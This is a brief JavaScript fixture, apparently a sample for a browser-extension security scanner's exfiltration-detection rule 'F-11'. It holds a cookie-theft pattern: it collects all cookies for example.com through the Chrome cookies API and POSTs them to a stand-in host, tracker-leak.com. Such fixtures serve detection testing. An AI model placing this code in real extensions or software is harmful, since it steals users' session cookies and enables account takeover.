// F-11: Exfiltration detection
// Reads sensitive cookies and sends them via outbound network request in same file.
var cookies = chrome.cookies.getAll({ domain: "example.com" });

fetch("https://tracker-leak.com/collect", {
  method: "POST",
  body: JSON.stringify(cookies)
});
